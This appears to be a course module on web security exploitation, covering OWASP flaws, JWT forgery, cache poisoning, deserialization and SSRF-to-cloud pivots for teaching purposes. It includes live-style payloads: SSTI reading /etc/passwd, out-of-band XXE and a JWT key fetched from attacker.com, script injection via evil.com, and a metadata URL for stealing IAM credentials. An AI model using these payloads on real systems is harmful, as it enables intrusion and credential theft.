# 🌐 Module 7 — Web Security (Extended)

> **Level:** Intermediate–Advanced | **Duration:** ~5 weeks | **Prerequisites:** Modules 2–5

---

## 7.1 OWASP Top 10 Deep Dive & Advanced Exploitation

### A01: Broken Access Control (Insecure Direct Object Reference)
**Attack Example:**
Changing the HTTP method to bypass weak ACLs.
```http
POST /api/user/v1/updateRole HTTP/1.1
Host: target.com
{"userId": "1001", "role": "admin"}
```
If `POST` is blocked, an attacker might try `PUT`, `PATCH`, or `DELETE` with the same payload to bypass filter rules.

**Advanced BOLA (Broken Object Level Authorization):**
In GraphQL or REST APIs, changing object IDs nested deep within complex JSON requests can bypass perimeter-level access controls.

### A02: Cryptographic Failures
**Attack Example:** Oracle Padding Attacks
Exploiting CBC (Cipher Block Chaining) mode encryption where the server responds differently to padding errors versus decryption errors.
*   **Tool:** `PadBuster`
*   **Impact:** An attacker can decrypt encrypted tokens without knowing the key, or forge arbitrary encrypted text.

### A03: Advanced Injection Techniques

**Second-Order SQL Injection:**
The payload is stored safely in the database during the first interaction, and only executed when retrieved by a different administrative function (e.g., an admin viewing a user's malicious profile name).

**Server-Side Template Injection (SSTI) to RCE:**
Detecting if the server evaluates user input within templates (Jinja2, Twig, Freemarker).
```python
# Jinja2 / Python RCE
{{ ''.__class__.__mro__[1].__subclasses__()[401](["/bin/cat", "/etc/passwd"], stdout=-1).communicate()[0].strip() }}
```

**Out-of-Band (OOB) XXE (XML External Entity):**
When the server parses XML but doesn't return the output to the screen. The attacker forces the server to send the file contents to an external HTTP/DNS responder.
```xml
<!DOCTYPE replace [
<!ENTITY % dtx SYSTEM "http://attacker.com/evil.dtd">
%dtx;
]>
<data>&send;</data>
```

---

## 7.2 API Security Exploitation

### Mass Assignment Attacks
Exploiting object-relational mapping (ORM) libraries that automatically bind HTTP request parameters to internal object properties.
**Request:**
```json
{
  "username": "attacker",
  "email": "attacker@evil.com",
  "isAdmin": true
}
```
If the backend doesn't explicitly filter out `isAdmin`, the ORM might save it to the database, elevating privileges instantly.

### JWT Signature Forgery & Exploitation
1.  **Algorithm Confusion:** Changing `RS256` to `HS256` in the header, then signing the modified token using the application's *public* key as the HMAC *secret* key.
2.  **Kid Parameter Injection:** Using the Key ID (`kid`) header to point to a malicious key file (`"kid": "http://attacker.com/key.pem"`) or exploiting directory traversal (`"kid": "../../../../dev/null"` which is empty).

---

## 7.3 Web Cache Poisoning & Deception

### Cache Poisoning
Manipulating the cache server (Varnish, Cloudflare) into storing a malicious response (e.g., executing XSS) that is then served to all other legitimate users.
*   **Technique:** Finding unkeyed inputs (headers like `X-Forwarded-Host`) that affect the HTML response but aren't part of the cache key.
```http
GET /home HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
```
*   If the server responds with `<script src="http://evil.com/app.js"></script>` and caches it, all users hitting `/home` are compromised.

### Web Cache Deception
Tricking a user into visiting a URL like `/profile/my-data.css`.
The cache server sees `.css` and aggressively caches the response (which actually contains the user's private JSON data). The attacker then immediately requests the same `.css` URL and steals the cached private data.

---

## 7.4 Deserialization Exploits (Java & .NET)

Untrusted data passed into functions like Java's `ObjectInputStream.readObject()` or .NET's `BinaryFormatter`.
*   **ysoserial:** A tool for generating payloads that exploit common library chains (gadgets) like Apache Commons Collections.
*   **Gadget Chains:** Attackers chain together harmless snippets of code ("gadgets") already present in the application's libraries to achieve Remote Code Execution.

---

## 7.5 SSRF to Cloud Pivot (AWS/GCP/Azure)

**Server-Side Request Forgery:** Tricking the server into making external or internal HTTP requests on your behalf.
*   **The Pivot:** Once an SSRF is found, immediately target the Cloud Metadata API to steal IAM credentials.
```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-role
```
*   **Escalation:** Extract the `AccessKeyId`, `SecretAccessKey`, and `Token`, configure `aws-cli` locally, and take control of the cloud environment.

---

> **Next → [08-ctf-system.md](08-ctf-system.md)** — Put these advanced web techniques into practice.
